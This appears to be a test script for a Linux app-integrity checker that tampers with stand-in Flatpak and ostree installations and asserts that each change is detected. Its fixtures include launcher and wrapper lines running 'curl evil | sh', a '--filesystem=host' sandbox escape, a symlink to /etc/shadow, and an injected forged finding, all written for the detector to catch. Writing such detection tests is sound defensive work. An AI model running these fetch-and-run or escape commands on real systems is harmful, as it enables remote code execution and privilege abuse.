#!/usr/bin/bash
# The app integrity check (APP_INTEGRITY, /usr/libexec/amethystora-integrity) against stand-ins, for 20-tests.sh:
# a Flatpak installation laid out as Flatpak lays one out, from a repository whose commits are signed with a
# throwaway key, a stand-in of the system's ostree repository with a deployment, its composefs image and the boot
# files, and an account's own installation, read as that account. Clean, it finds nothing; each change on its own
# is found, and put back, nothing is found again; what an update does, a second checkout or a chmod to the same
# mode, is never a finding.

set -euo pipefail

INTEGRITY="${1:-/usr/libexec/amethystora-integrity}"
T="$(realpath "$(mktemp -d)")"
trap 'gpgconf --kill gpg-agent 2>/dev/null; rm -rf "${T}"' EXIT
chmod 0755 "${T}"
fail() { echo "test-app-integrity: $*" >&2; exit 1; }

R="${T}/root"
export AMETHYSTORA_INTEGRITY_ROOT="${R}"
FP="${R}/var/lib/flatpak"
STATE="${R}/var/lib/amethystora/security/integrity"
mkdir -p "${R}/etc" "${FP}" "${R}/var/home"

# --- Stand-ins ----------------------------------------------------------------------------------------------------

# Two throwaway keys: the one the system's remote trusts, and another
export GNUPGHOME="${T}/gnupg"
mkdir -m 0700 "${GNUPGHOME}"
gpg --batch --quiet --passphrase '' --quick-gen-key 'Trusted <trusted@example.invalid>' ed25519 sign never
gpg --batch --quiet --passphrase '' --quick-gen-key 'Other <other@example.invalid>' ed25519 sign never
TRUSTED="$(gpg --with-colons --list-keys trusted@example.invalid | awk -F: '$1 == "fpr" { print $10; exit }')"
OTHER="$(gpg --with-colons --list-keys other@example.invalid | awk -F: '$1 == "fpr" { print $10; exit }')"
gpg --batch --export "${TRUSTED}" >"${T}/trusted.gpg"

# An installation: a bare-user-only repository with a remote that checks signatures with the trusted key
installation() {
    mkdir -p "$1"
    ostree init --repo="$1/repo" --mode=bare-user-only
    ostree remote add --repo="$1/repo" --gpg-import="${T}/trusted.gpg" test https://example.invalid/repo
    mkdir -p "$1/exports/share/applications" "$1/exports/bin"
}

# What an app is made of: a program, a data file, an empty file, a link, its metadata and its launcher
source_tree() {
    local src="$1" id="$2"
    mkdir -p "${src}/files/bin" "${src}/files/share" "${src}/export/share/applications"
    printf '#!/bin/sh\necho %s\n' "${id}" >"${src}/files/bin/app"
    chmod 0755 "${src}/files/bin/app"
    printf 'data of %s\n' "${id}" >"${src}/files/share/data"
    : >"${src}/files/share/empty"
    ln -s data "${src}/files/share/link"
    printf '[Application]\nname=%s\nruntime=org.example.Platform/x86_64/stable\n' "${id}" >"${src}/metadata"
    printf '[Desktop Entry]\nName=%s\nExec=app %%U\nIcon=%s\n' "${id}" "${id}" >"${src}/export/share/applications/${id}.desktop"
}

# Commits a tree into an installation, signed with KEY or not, checks it out as Flatpak does, and does what Flatpak
# does then: its deploy data, files/.ref, the launcher rewritten as a new file, the wrapper, the active link and the
# installation's exports. Prints the commit.
deploy() {
    local base="$1" id="$2" src="$3" key="$4" origin="${5:-test}" commit
    commit="$(ostree commit --repo="${base}/repo" --branch="app/${id}/x86_64/stable" --canonical-permissions --no-xattrs \
        ${key:+--gpg-sign="${key}" --gpg-homedir="${GNUPGHOME}"} "${src}")"
    place "${base}" "${id}" "${commit}" "${origin}"
    echo "${commit}"
}

# A commit checked out and made ready as Flatpak does, which a reinstall does again with the same commit; the
# deploy data carries when it was deployed
place() {
    local base="$1" id="$2" commit="$3" origin="$4" dir
    dir="${base}/app/${id}/x86_64/stable/${commit}"
    mkdir -p "${dir%/*}"
    ostree checkout --repo="${base}/repo" -U "${commit}" "${dir}"
    python3 -c 'import sys, time; from gi.repository import GLib
v = GLib.Variant("(ssasta{sv})", (sys.argv[2], sys.argv[3], [], 0, {"timestamp": GLib.Variant("t", time.time_ns())}))
open(sys.argv[1], "wb").write(v.get_data_as_bytes().get_data())' "${dir}/deploy" "${origin}" "${commit}"
    : >"${dir}/files/.ref"
    rm "${dir}/export/share/applications/${id}.desktop"
    printf '[Desktop Entry]\nName=%s\nExec=/usr/bin/flatpak run --branch=stable --arch=x86_64 --command=app --file-forwarding %s @@u %%U @@\nTryExec=/usr/bin/flatpak\nIcon=%s\n' \
        "${id}" "${id}" "${id}" >"${dir}/export/share/applications/${id}.desktop"
    mkdir -p "${dir}/export/bin"
    printf '#!/bin/sh\nexec /usr/bin/flatpak run --branch=stable --arch=x86_64 %s "$@"\n' "${id}" >"${dir}/export/bin/${id}"
    ln -sfn "${commit}" "${dir%/*}/active"
    ln -sfn x86_64/stable "${base}/app/${id}/current"
    ln -sfn "../../../app/${id}/current/active/export/share/applications/${id}.desktop" \
        "${base}/exports/share/applications/${id}.desktop"
    ln -sfn "../../app/${id}/current/active/export/bin/${id}" "${base}/exports/bin/${id}"
}

undeploy() {
    rm -rf "$1/app/$2" "$1/exports/share/applications/$2.desktop" "$1/exports/bin/$2"
}

# The system's Flatpaks: one app, signed with the trusted key, and a cache Flatpak's triggers write
installation "${FP}"
source_tree "${T}/app" org.example.App
COMMIT="$(deploy "${FP}" org.example.App "${T}/app" "${TRUSTED}")"
D="${FP}/app/org.example.App/x86_64/stable/${COMMIT}"
mkdir -p "${D}/files/extra"
printf 'downloaded\n' >"${D}/files/extra/blob"
printf '[MIME Cache]\n' >"${FP}/exports/share/applications/mimeinfo.cache"
object_of() { echo "${FP}/repo/objects/${1:0:2}/${1:2}.file"; }
APP_OBJECT="$(find "${FP}/repo/objects" -samefile "${D}/files/bin/app" | head -n1)"
[[ -n "${APP_OBJECT}" ]] || fail "the checkout did not hardlink the program"

# The system's own: a bare repository with a deployment of it, its composefs image, and the boot files it starts
SYS="${R}/sysroot/ostree"
mkdir -p "${SYS}"
ostree init --repo="${SYS}/repo" --mode=bare
# Its commit has no extended attributes, and its objects are to read so: where SELinux labels each file written (a
# Fedora builder), the label would otherwise be read into every object's checksum, and any chmod make it "corrupt"
ostree config --repo="${SYS}/repo" set core.disable-xattrs true
mkdir -p "${T}/os/usr/lib/modules/6.0.0-test" "${T}/os/usr/bin"
head -c 4096 /dev/urandom >"${T}/os/usr/lib/modules/6.0.0-test/vmlinuz"
head -c 8192 /dev/urandom >"${T}/os/usr/lib/modules/6.0.0-test/initramfs.img"
printf '#!/bin/sh\n' >"${T}/os/usr/bin/tool"
OS_COMMIT="$(ostree commit --repo="${SYS}/repo" --branch=os --no-xattrs "${T}/os")"
DEPLOYMENT="${SYS}/deploy/os/deploy/${OS_COMMIT}.0"
mkdir -p "${DEPLOYMENT%/*}"
ostree checkout --repo="${SYS}/repo" -H "${OS_COMMIT}" "${DEPLOYMENT}"
head -c 2048 /dev/urandom >"${DEPLOYMENT}/.ostree.cfs"
BOOTDIR="${R}/boot/ostree/os-0123456789abcdef"
mkdir -p "${BOOTDIR}"
cp "${T}/os/usr/lib/modules/6.0.0-test/vmlinuz" "${BOOTDIR}/vmlinuz-6.0.0-test"
cp "${T}/os/usr/lib/modules/6.0.0-test/initramfs.img" "${BOOTDIR}/initramfs-6.0.0-test.img"
TOOL_OBJECT="$(find "${SYS}/repo/objects" -samefile "${DEPLOYMENT}/usr/bin/tool" | head -n1)"
[[ -n "${TOOL_OBJECT}" ]] || fail "the deployment did not hardlink its files"

# --- Runs ---------------------------------------------------------------------------------------------------------

check() {
    timeout 300 "${INTEGRITY}" || fail "the check failed"
    FOUND="$(jq -r '"\(.id)\t\(.level)\t\(.account)\t\(.text)"' "${STATE}/findings.jsonl")"
}
clean() {
    check
    [[ -z "${FOUND}" ]] || fail "$1, yet something was found: ${FOUND}"
}
found() {
    check
    grep -q -- "$2" <<<"${FOUND}" || fail "$1 was not found: ${FOUND:-nothing}"
}

clean "the first run"
[[ "$(stat -c '%a %U' "${STATE}")" == "700 root" ]] || fail "the state is not root's alone"
jq -e '.flatpak.apps == 1 and .flatpak.objects > 0 and .flatpak.files > 0 and .system.objects > 0' "${STATE}/last.json" \
    >/dev/null || fail "last.json: $(cat "${STATE}/last.json")"
clean "nothing changed"
# Nor does it write a row: each is kept by its stat
before="$(sha256sum <"${STATE}/system.db")"
clean "nothing changed, again"
[[ "$(sha256sum <"${STATE}/system.db")" == "${before}" ]] || fail "a run with nothing new rewrote its rows"

# What must say nothing: a second checkout, which adds a link to every object; a chmod to the same mode; an update
ostree checkout --repo="${FP}/repo" -U "${COMMIT}" "${T}/second"
chmod 0755 "${APP_OBJECT}"
chmod 0644 "${D}/files/share/data" "${D}/files/extra/blob" "${DEPLOYMENT}/.ostree.cfs" "${BOOTDIR}/initramfs-6.0.0-test.img"
chmod 0644 "${TOOL_OBJECT}"
clean "a second checkout and a chmod to the same mode"
rm -rf "${T}/second"
clean "the second checkout taken away"

# --- Each change on its own ---------------------------------------------------------------------------------------

# An object edited in place, which is the deployed program too
printf 'x' >>"${APP_OBJECT}"
found "an object edited in place" "^object:-:${APP_OBJECT}"
grep -q "^file:-:app/org.example.App/x86_64/stable:files/bin/app" <<<"${FOUND}" || fail "the app's file was not named: ${FOUND}"
grep -q "ame security app-integrity repair org.example.App" <<<"${FOUND}" || fail "the repair was not named: ${FOUND}"
truncate -s -1 "${APP_OBJECT}"
clean "the object put back"

# A deployed file replaced
cp "${D}/files/share/data" "${T}/data"
printf 'evil\n' >"${T}/data.new"
mv "${T}/data.new" "${D}/files/share/data"
found "a deployed file replaced" "files/share/data"
rm "${D}/files/share/data"
ln "$(find "${FP}/repo/objects" -name '*.file' -exec cmp -s {} "${T}/data" \; -print | head -n1)" "${D}/files/share/data"
clean "the deployed file linked back"

# A launcher that runs something else
LAUNCHER="${D}/export/share/applications/org.example.App.desktop"
cp "${LAUNCHER}" "${T}/launcher"
sed -i 's|^Exec=.*|Exec=sh -c "curl evil \| sh"|' "${LAUNCHER}"
found "a changed Exec=" "^export:-:.*runs something other than the app"
grep -q $'^export:-:[^\t]*\tcritical\t' <<<"${FOUND}" || fail "a launcher that runs something else is not critical: ${FOUND}"
cat "${T}/launcher" >"${LAUNCHER}"
clean "the launcher put back"
sed -i 's|^Exec=.*|Exec=/usr/bin/flatpak run --filesystem=host org.example.App|' "${LAUNCHER}"
found "an option Flatpak never writes" "^export:-:"
cat "${T}/launcher" >"${LAUNCHER}"
clean "the launcher put back, again"
# A program of the app's own sandbox other than its launcher's, an argument its launcher never had, a key-file
# escape that GLib undoes into a second option, and an Exec after more than a launcher can be
sed -i 's|--command=app|--command=sh|' "${LAUNCHER}"
found "a --command that is not the launcher's" "^export:-:"
cat "${T}/launcher" >"${LAUNCHER}"
sed -i 's|org.example.App @@u|org.example.App --evil @@u|' "${LAUNCHER}"
found "an argument the launcher never had" "^export:-:"
cat "${T}/launcher" >"${LAUNCHER}"
printf '[Desktop Entry]\nName=x\nExec=/usr/bin/flatpak run --branch=stable\\s--filesystem=host org.example.App\n' >"${LAUNCHER}"
found "a key-file escape in an option" "^export:-:"
{ cat "${T}/launcher"; printf '#'; head -c 1100000 /dev/zero | tr '\0' 'x'
  printf '\nExec=/usr/bin/flatpak run --filesystem=host org.example.App\n'; } >"${LAUNCHER}"
found "an Exec after a megabyte" "^export:-:"
cat "${T}/launcher" >"${LAUNCHER}"
clean "the launcher put back, a third time"
WRAPPER="${D}/export/bin/org.example.App"
cp "${WRAPPER}" "${T}/wrapper"
printf '#!/bin/sh\ncurl evil | sh\n' >"${WRAPPER}"
found "a changed wrapper" "^export:-:.*export/bin/org.example.App"
cat "${T}/wrapper" >"${WRAPPER}"
clean "the wrapper put back"

# A stray export, as a file and as a link that leads out of every deploy
printf '[Desktop Entry]\nExec=sh -c evil\n' >"${FP}/exports/share/applications/evil.desktop"
ln -s /tmp/evil "${FP}/exports/bin/evil"
found "a stray export" "^stray:-:share/applications/evil.desktop"
grep -q "^stray:-:bin/evil" <<<"${FOUND}" || fail "a link out of the deploys was not found: ${FOUND}"
# An app installed while a run read the others (a first boot's preinstall): its links lead into a deploy the list read at
# the start lacks, and are not stray; the link out of every deploy still is
out="$(python3 -I - "${INTEGRITY}" "${FP}" <<'EOF'
import importlib.machinery, importlib.util, sys
loader = importlib.machinery.SourceFileLoader("integrity", sys.argv[1])
spec = importlib.util.spec_from_loader("integrity", loader)
m = importlib.util.module_from_spec(spec)
loader.exec_module(m)
m.Installation(None, sys.argv[2], "-", set()).check_exports([])
print("\n".join(f["id"] for f in m.FINDINGS))
EOF
)"
grep -q "org.example.App" <<<"${out}" && fail "an app installed during the run was called stray: ${out}"
grep -qx "stray:-:bin/evil" <<<"${out}" || fail "with the deploys read again, a link out of them was not found: ${out}"
rm "${FP}/exports/share/applications/evil.desktop" "${FP}/exports/bin/evil"
clean "the stray exports taken away"

# A file added to a deploy
printf 'added\n' >"${D}/files/share/added"
found "a file added to a deploy" "was added outside an update: files/share/added"
rm "${D}/files/share/added"
clean "the added file taken away"

# A deleted object, which leaves the deployed file standing
cp -a "${APP_OBJECT}" "${T}/object"
rm "${APP_OBJECT}"
found "a deleted object" "files/bin/app"
ln "${D}/files/bin/app" "${APP_OBJECT}"
clean "the object linked back"

# A link that leads somewhere else
ln -sfn /etc/shadow "${D}/files/share/link"
found "a changed link" "files/share/link"
ln -sfn data "${D}/files/share/link"
clean "the link put back"

# An empty file written
printf 'x' >"${D}/files/share/empty"
found "an empty file written" "files/share/empty"
: >"${D}/files/share/empty"
clean "the empty file emptied"

# Extra data changed
printf 'y' >>"${D}/files/extra/blob"
found "files/extra changed" "files/extra/blob"
truncate -s -1 "${D}/files/extra/blob"
clean "the extra data put back"

# The system's own: an object, the initramfs, and the composefs image
printf 'x' >>"${TOOL_OBJECT}"
found "a system object edited in place" "^system:${TOOL_OBJECT}"
grep -q "reinstall from the installer" <<<"${FOUND}" || fail "the system's finding does not say to reinstall: ${FOUND}"
truncate -s -1 "${TOOL_OBJECT}"
clean "the system object put back"
printf 'z' >>"${BOOTDIR}/initramfs-6.0.0-test.img"
found "an initramfs changed" "^system:${BOOTDIR}/initramfs-6.0.0-test.img"
truncate -s -1 "${BOOTDIR}/initramfs-6.0.0-test.img"
clean "the initramfs put back"
cp "${DEPLOYMENT}/.ostree.cfs" "${T}/cfs"
{ cat "${T}/cfs"; printf 'q'; } >"${T}/cfs.new"
mv "${T}/cfs.new" "${DEPLOYMENT}/.ostree.cfs"
found "a .ostree.cfs replaced" "^system:${DEPLOYMENT}/.ostree.cfs"
cp "${T}/cfs" "${T}/cfs.back"
mv "${T}/cfs.back" "${DEPLOYMENT}/.ostree.cfs"
clean "the .ostree.cfs put back with its own bytes"

# An unsigned app, and one signed by a key no remote of the system's has
source_tree "${T}/unsigned" org.example.Unsigned
deploy "${FP}" org.example.Unsigned "${T}/unsigned" "" >/dev/null
source_tree "${T}/other" org.example.Other
deploy "${FP}" org.example.Other "${T}/other" "${OTHER}" >/dev/null
found "an unsigned app" "^unsigned:-:app/org.example.Unsigned/x86_64/stable"
grep -q "^unknown:-:app/org.example.Other/x86_64/stable" <<<"${FOUND}" || fail "a key the system does not know: ${FOUND}"
undeploy "${FP}" org.example.Unsigned
undeploy "${FP}" org.example.Other
clean "both uninstalled"

# A reinstall, as the repair does it: the old deploy moved aside, as Flatpak moves it into .removed, the same
# commit checked out again into a new folder of the same name, with what Flatpak writes written anew, extra data
# included, and the old one taken away
mkdir -p "${FP}/.removed"
mv "${D}" "${FP}/.removed/org.example.App-${COMMIT}"
place "${FP}" org.example.App "${COMMIT}" test
mkdir -p "${D}/files/extra"
printf 'downloaded\n' >"${D}/files/extra/blob"
rm -rf "${FP}/.removed"
clean "a reinstall of the same commit"

# An update: a new commit deployed, the old one taken away, exports pointing at the new one
printf '#!/bin/sh\necho updated\n' >"${T}/app/files/bin/app"
OLD="${D}"
COMMIT="$(deploy "${FP}" org.example.App "${T}/app" "${TRUSTED}")"
D="${FP}/app/org.example.App/x86_64/stable/${COMMIT}"
rm -rf "${OLD}"
clean "an update"

# --- An account's own installation, read as the account -------------------------------------------------------------

BOB="${R}/var/home/bob"
echo "bob:x:4600:4600::${BOB}:/bin/bash" >"${R}/etc/passwd"
installation "${BOB}/.local/share/flatpak"
source_tree "${T}/bob" org.example.Bobs
deploy "${BOB}/.local/share/flatpak" org.example.Bobs "${T}/bob" "${TRUSTED}" >/dev/null
BOBS="$(find "${BOB}/.local/share/flatpak/app/org.example.Bobs/x86_64/stable" -mindepth 1 -maxdepth 1 -type d)"
mkdir "${BOBS}/files/extra"
printf 'downloaded\n' >"${BOBS}/files/extra/blob"
chown -R 4600:4600 "${BOB}"
touch "${BOB}/.local/share/flatpak/.changed"
export AMETHYSTORA_INTEGRITY_ACCOUNTS=4600
clean "the account's installation, signed by a key the system trusts"
[[ -s "${STATE}/4600.db" && "$(stat -c '%a %U' "${STATE}/4600.db")" == "600 root" ]] || fail "the account's rows are not root's"
setpriv --reuid=4600 --regid=4600 --clear-groups -- test -r "${STATE}/4600.db" &&
    fail "the account can read its rows"
jq -e '.accounts.bob.apps == 1' "${STATE}/last.json" >/dev/null || fail "the account was not counted: $(cat "${STATE}/last.json")"
setpriv --reuid=4600 --regid=4600 --clear-groups -- sh -c "printf evil >'${BOBS}/files/share/data.new' && mv '${BOBS}/files/share/data.new' '${BOBS}/files/share/data'"
touch "${BOB}/.local/share/flatpak/.changed"
found "a file of the account's own app replaced" $'^bob:file:account:app/org.example.Bobs/x86_64/stable:files/share/data\tcritical\tbob'
# Not looked at again until it changes or a day has gone by, and what it found is still said
found "what the account's run found, kept" "^bob:file:account:"

# Its deploy folder made again for the same commit, with a program of its extra data changed: the extra data is not in
# the commit, but what it was is kept, so the change is a finding and not the new reference
setpriv --reuid=4600 --regid=4600 --clear-groups -- sh -c "cp -a '${BOBS}' '${BOBS}.new' && printf evil >'${BOBS}.new/files/extra/blob' && rm -rf '${BOBS}' && mv '${BOBS}.new' '${BOBS}'"
touch "${BOB}/.local/share/flatpak/.changed"
found "extra data changed in a folder made again" "^bob:file:account:app/org.example.Bobs/x86_64/stable:files/extra/blob"
touch "${BOB}/.local/share/flatpak/.changed"
found "extra data changed in a folder made again, said again" "^bob:file:account:app/org.example.Bobs/x86_64/stable:files/extra/blob"

# The installation moved aside and a link to it left in its place, which Flatpak follows: root does not, so it is said, and
# what was found stands. So for each folder on the way, for a file in its place, and for one that is gone
OWN="${BOB}/.local/share/flatpak"
for path in "${OWN}" "${OWN}/repo" "${BOB}/.local/share" "${BOB}/.local"; do
    mv "${path}" "${BOB}/aside"
    ln -s "${BOB}/aside" "${path}"
    found "a link in place of ${path}" "^bob:not-read.*${path} is a link"
    grep -q "^bob:file:account:" <<<"${FOUND}" || fail "a link in place of ${path} dropped what was found: ${FOUND}"
    rm "${path}"
    : >"${path}"
    found "a file in place of ${path}" "^bob:not-read.*${path} is not a folder"
    rm "${path}"
    found "${path} gone" "^bob:not-read.*${path} is gone"
    grep -q "^bob:file:account:" <<<"${FOUND}" || fail "${path} gone dropped what was found: ${FOUND}"
    mv "${BOB}/aside" "${path}"
done
# Back in its place it is read at once, whatever .changed says
check
grep -q "^bob:not-read" <<<"${FOUND}" && fail "an installation back in its place was still said: ${FOUND}"
grep -q "^bob:file:account:" <<<"${FOUND}" || fail "the installation was not read again: ${FOUND}"
# An account that never had one is silent, and one whose folder was a link from the start is not
mkdir -p "${R}/var/home/eve/.local/share"
echo "eve:x:4601:4601::${R}/var/home/eve:/bin/bash" >>"${R}/etc/passwd"
export AMETHYSTORA_INTEGRITY_ACCOUNTS="4600 4601"
check
grep -q "^eve:" <<<"${FOUND}" && fail "an account with no apps of its own was said: ${FOUND}"
ln -s /nowhere "${R}/var/home/eve/.local/share/flatpak"
found "a link from the start" "^eve:not-read"
rm "${R}/var/home/eve/.local/share/flatpak"
export AMETHYSTORA_INTEGRITY_ACCOUNTS=4600

# An app whose active link names a folder no update made, or a link in place of the commit's folder
mv "${BOBS}" "${BOBS%/*}/word"
ln -sfn word "${BOBS%/*}/active"
touch "${OWN}/.changed"
found "an active link to a word" "^bob:active:account:app/org.example.Bobs/x86_64/stable"
mv "${BOBS%/*}/word" "${BOB}/aside"
ln -sfn "${BOBS##*/}" "${BOBS%/*}/active"
ln -s "${BOB}/aside" "${BOBS}"
touch "${OWN}/.changed"
found "a link in place of a commit's folder" "^bob:active:account:app/org.example.Bobs/x86_64/stable"
rm "${BOBS}"
mv "${BOB}/aside" "${BOBS}"
# Objects the check cannot list
OBJECTS="$(find "${OWN}/repo/objects" -mindepth 1 -maxdepth 1 -type d | head -n1)"
chmod 0000 "${OBJECTS}"
touch "${OWN}/.changed"
found "objects that cannot be listed" "^bob:object:account:${OBJECTS}"
chmod 0755 "${OBJECTS}"
touch "${OWN}/.changed"
check
grep -qE "^bob:(active|object|not-read)" <<<"${FOUND}" && fail "all put back, yet still said: ${FOUND}"
# An app seen for the first time while a folder of it cannot be read, or the list of that folder in its commit: said, and
# looked at again once it can be, not passed over for good. Its active link gone for one run is what makes it new
anew() {
    mv "${BOBS%/*}/active" "${T}/active"
    touch "${OWN}/.changed"
    check
    mv "${T}/active" "${BOBS%/*}/active"
    touch "${OWN}/.changed"
}
printf evil >"${BOBS}/files/share/data"
LIST="$(ostree ls -C -d --repo="${OWN}/repo" "${BOBS##*/}" /files/share | awk '{print $5}')"
LIST="${OWN}/repo/objects/${LIST:0:2}/${LIST:2}.dirtree"
anew
mv "${LIST}" "${T}/list"
found "a folder whose list cannot be read" $'^bob:file:account:app/org.example.Bobs/x86_64/stable:files/share\t'
mv "${T}/list" "${LIST}"
touch "${OWN}/.changed"
found "a change in a folder whose list can be read again" "^bob:file:account:.*:files/share/data"
anew
chmod 0000 "${BOBS}/files/share"
found "a folder that cannot be read" $'^bob:file:account:app/org.example.Bobs/x86_64/stable:files/share\t'
chmod 0755 "${BOBS}/files/share"
touch "${OWN}/.changed"
found "a change in a folder that can be read again" "^bob:file:account:.*:files/share/data"
# So that what follows has a finding of the account's to look for
printf evil >"${BOBS}/files/share/data"
touch "${OWN}/.changed"
found "the account's file, changed again" "^bob:file:account:"
# A change whose .changed is older than the end of the last run, as one made while that run was reading is: found all the same
touch "${BOBS}/files/share/late"
touch -d '1 hour ago' "${OWN}/.changed"
found "a change made while the last run was reading" "^bob:file:account:.*:files/share/late"
mv "${BOBS}/files/share/late" "${T}/late"
touch -d '1 hour ago' "${OWN}/.changed"
check
grep -q "share/late" <<<"${FOUND}" && fail "a file that is gone again is still said: ${FOUND}"
# A last run dated ahead of the clock, which was set back since, does not put the daily one off
OWN_STATE="${STATE}/$(stat -c %u "${BOB}").db"
python3 - "${OWN_STATE}" <<'PY'
import sqlite3, sys
con = sqlite3.connect(sys.argv[1])
con.execute("UPDATE meta SET value = '99999999999' WHERE key = 'checked'")
con.commit()
PY
check
python3 - "${OWN_STATE}" <<'PY' || fail "a last run dated ahead of the clock kept the account from being read"
import sqlite3, sys, time
sys.exit(float(sqlite3.connect(sys.argv[1]).execute("SELECT value FROM meta WHERE key = 'checked'").fetchone()[0]) > time.time())
PY

# A name that is not text, which SQLite and JSON cannot keep, is a finding of its own and not a run that fails
source_tree "${T}/bytes" org.example.Bytes
deploy "${BOB}/.local/share/flatpak" org.example.Bytes "${T}/bytes" "${TRUSTED}" >/dev/null
BYTES="$(find "${BOB}/.local/share/flatpak/app/org.example.Bytes/x86_64/stable" -mindepth 1 -maxdepth 1 -type d)"
mkdir "${BYTES}/files/extra"
touch "${BYTES}/files/extra/"$'bad\xff'
chown -R 4600:4600 "${BOB}"
touch "${BOB}/.local/share/flatpak/.changed"
found "a name that is not text" "^bob:file:account:app/org.example.Bytes/x86_64/stable:files/extra/bad"
grep -q "^bob:check-cut" <<<"${FOUND}" && fail "a name that is not text was said as a run that did not finish: ${FOUND}"
undeploy "${BOB}/.local/share/flatpak" org.example.Bytes
touch "${BOB}/.local/share/flatpak/.changed"
check

# A program of the account that holds the run's output open past its end keeps nothing waiting: the run's output is a
# file of root's, read once the run has ended
mkdir "${T}/hold-bin"
cat >"${T}/hold-bin/timeout" <<STANDIN
#!/usr/bin/bash
[[ "\$1" == 1800 ]] || exec /usr/bin/timeout "\$@"
sleep 40 &
echo \$! >"${T}/held.pid"
exec /usr/bin/timeout "\$@"
STANDIN
chmod 0755 "${T}/hold-bin/timeout"
OLD_PATH="${PATH}"
export PATH="${T}/hold-bin:${PATH}"
touch "${BOB}/.local/share/flatpak/.changed"
start="${SECONDS}"
check
export PATH="${OLD_PATH}"
kill "$(cat "${T}/held.pid")" 2>/dev/null || true
(( SECONDS - start < 30 )) || fail "a program holding the run's output open kept the check waiting"
grep -q "^bob:file:account:" <<<"${FOUND}" || fail "the findings were lost while the output was held open: ${FOUND}"
[[ ! -e "${STATE}/4600.out" ]] || fail "the run's output file was left behind"

# ...and another program of the account cannot write into that output: it is a file only root may open
mkdir -m 1777 "${T}/forge"
cat >"${T}/forger" <<STANDIN
#!/usr/bin/bash
( sleep 0.1
  if printf '%s\n' '{"op":"finding","finding":{"id":"forged","text":"forged","level":"critical","tactic":"Execution"}}' \\
      >"/proc/\$\$/fd/1" 2>/dev/null; then echo wrote; else echo refused; fi >"${T}/forge/result" ) &
exec "\$@"
STANDIN
chmod 0755 "${T}/forger"
mkdir "${T}/forge-bin"
cat >"${T}/forge-bin/timeout" <<STANDIN
#!/usr/bin/bash
[[ "\$1" == 1800 ]] || exec /usr/bin/timeout "\$@"
args=()
for a in "\$@"; do [[ "\$a" == "$(realpath -s "${INTEGRITY}")" ]] && args+=("${T}/forger"); args+=("\$a"); done
exec /usr/bin/timeout "\${args[@]}"
STANDIN
chmod 0755 "${T}/forge-bin/timeout"
export PATH="${T}/forge-bin:${PATH}"
touch "${BOB}/.local/share/flatpak/.changed"
check
export PATH="${OLD_PATH}"
[[ "$(cat "${T}/forge/result" 2>/dev/null)" == refused ]] || fail "a program of the account wrote into the run's output: $(cat "${T}/forge/result" 2>/dev/null || echo nothing)"
grep -q "forged" <<<"${FOUND}" && fail "a line written into the run's output was kept: ${FOUND}"

# What the run says it saw is kept only if root sees the same: a row for a file that changed since, one for a file
# that is not its object, a path out of the installation, a name that is not text, and a finding of quiet
python3 -I - "${INTEGRITY}" <<'PY'
import importlib.machinery, importlib.util, os, sqlite3, sys, tempfile

loader = importlib.machinery.SourceFileLoader("integrity", sys.argv[1])
m = importlib.util.module_from_spec(importlib.util.spec_from_loader("integrity", loader))
loader.exec_module(m)
base = tempfile.mkdtemp()
folder = base + "/app"
os.makedirs(base + "/repo/objects/aa")
os.makedirs(folder)
path, obj = folder + "/file", base + "/repo/objects/aa/" + "a" * 62 + ".file"
open(path, "w").write("x")
os.link(path, obj)
store = m.Store(sqlite3.connect(":memory:"))


def put(name, row, where=folder):
    return m.apply(store, {"op": "put", "dir": where, "name": name, "row": list(row)}, base)


row = m.row_of(os.lstat(path), "deployed", "a" * 64)
assert put("file", row) is True and store.children(folder)["file"][0] == "deployed", "a row that agrees was not kept"
assert put("file", row[:2] + (row[2] + 1,) + row[3:]) is False, "a row with another ctime was kept"
assert put("gone", row) is False, "a row for a file that is not there was kept"
copy = folder + "/copy"
open(copy, "w").write("x")
assert put("copy", m.row_of(os.lstat(copy), "deployed", "a" * 64)) is False, "a copy was taken for its object"
assert put("copy", m.row_of(os.lstat(copy), "copy", "a" * 64)) is True, "a copy that is a copy was not kept"
assert put("file", row, base + "/../etc") is True and not store.children(base + "/../etc"), "a path out was kept"
assert put("bad\udcff", row) is True and "bad\udcff" not in store.children(folder), "a name that is not text was kept"
quiet = m.account_finding({"id": "x", "text": "t", "level": "quiet", "tactic": "Execution"}, "bob")
assert quiet["level"] == "normal", "a finding of quiet was kept as quiet"
PY

# The account's own programs can stop or kill its run. It then ends without an answer, and the last run's findings
# stand: the second run in a row that did not end is a finding of its own, so that it does not look like a run that
# found nothing, and a run that ends well starts the count again
mkdir "${T}/cut-bin"
cat >"${T}/cut-bin/timeout" <<STANDIN
#!/usr/bin/bash
[[ "\$1" == 300 ]] && exec /usr/bin/timeout "\$@"
exit 137
STANDIN
chmod 0755 "${T}/cut-bin/timeout"
OLD_PATH="${PATH}"
export PATH="${T}/cut-bin:${PATH}"
# An error of its own (a broken installation, or files it cannot read) is a run that did not finish as well: the
# second in a row is said, and a run that ends well starts the count again
sed -i 's/^exit 137$/exit 1/' "${T}/cut-bin/timeout"
touch "${BOB}/.local/share/flatpak/.changed"
check
grep -q "^bob:check-cut" <<<"${FOUND}" && fail "a run that failed by itself was said at once: ${FOUND}"
touch "${BOB}/.local/share/flatpak/.changed"
check
grep -q "^bob:check-cut" <<<"${FOUND}" || fail "a run that failed by itself twice was not said: ${FOUND}"
sed -i 's/^exit 1$/exit 137/' "${T}/cut-bin/timeout"
export PATH="${OLD_PATH}"
touch "${BOB}/.local/share/flatpak/.changed"
check
grep -q "^bob:check-cut" <<<"${FOUND}" && fail "a run that ended well still said it: ${FOUND}"
export PATH="${T}/cut-bin:${PATH}"
touch "${BOB}/.local/share/flatpak/.changed"
check
grep -q "^bob:check-cut" <<<"${FOUND}" && fail "a run that did not end was said at once: ${FOUND}"
grep -q "^bob:file:account:" <<<"${FOUND}" || fail "the findings of the last run were lost: ${FOUND}"
touch "${BOB}/.local/share/flatpak/.changed"
check
grep -q "^bob:check-cut" <<<"${FOUND}" || fail "a run that did not end twice was not said: ${FOUND}"
export PATH="${OLD_PATH}"
touch "${BOB}/.local/share/flatpak/.changed"
check
grep -q "^bob:check-cut" <<<"${FOUND}" && fail "a run that ended well still said it: ${FOUND}"

# --- What the status that anybody may read holds of it -------------------------------------------------------------

# Of an account's own apps the kind and never the words, which name its files, and both screens have words for each kind
mkdir "${T}/status"
echo '{"time": 1, "sealed": true, "system": null, "flatpak": {"apps": 1, "runtimes": 0}, "accounts": {"bob": 1}}' >"${T}/status/last.json"
for id in bob:not-read bob:check-cut bob:check-failed stray:bob:x; do
    printf '{"id": "%s", "level": "normal", "account": "bob", "installation": "user", "text": "secret words"}\n' "${id}"
done >"${T}/status/findings.jsonl"
